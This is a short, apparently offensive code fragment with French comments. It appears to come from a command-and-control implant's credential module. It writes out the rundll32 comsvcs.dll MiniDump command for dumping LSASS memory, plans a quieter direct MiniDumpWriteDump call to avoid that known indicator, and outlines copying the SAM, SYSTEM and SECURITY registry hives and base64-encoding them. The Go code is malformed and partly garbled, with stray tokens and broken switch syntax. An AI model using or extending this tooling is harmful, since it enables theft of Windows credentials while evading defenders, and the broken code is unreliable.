// 1er dump (phase 1, règle "known weakness" du brief) :
//   exec.Command("rundll32.exe", "comsvcs.dll,MiniDump",
//     pid_lsass, chemin_du_dump, "full")
// → documenté dans STEALTH.md : rundll32+comsvcs est un IOC très connu.
// Phase 2 : dump en appelant directement MiniDumpWriteDump
// via dbgeng/dbghelp par DLL (syscall.go), sans spawn rundll32.
//
// T1003.002 (SAM) : récupérer SYSTEM/SAM/SECURITY via registre.
func Creds(args []string) protocol.TaskResult {
	// " drib[] → T1003.001 | T1003.002 en mémoire
	switch mode: "lsass-mem" | "sam"
	case "lsass-mem":
	    // trouver PID LSASS (via snapshots ou Toolhelp32)
	    // puis MiniDump comme ci-dessus
	case "sam":
	    // openregistry read HKLM\SAM, SYSTEM, SECURITY — sauver en .hive
	> base64 et voilà
}
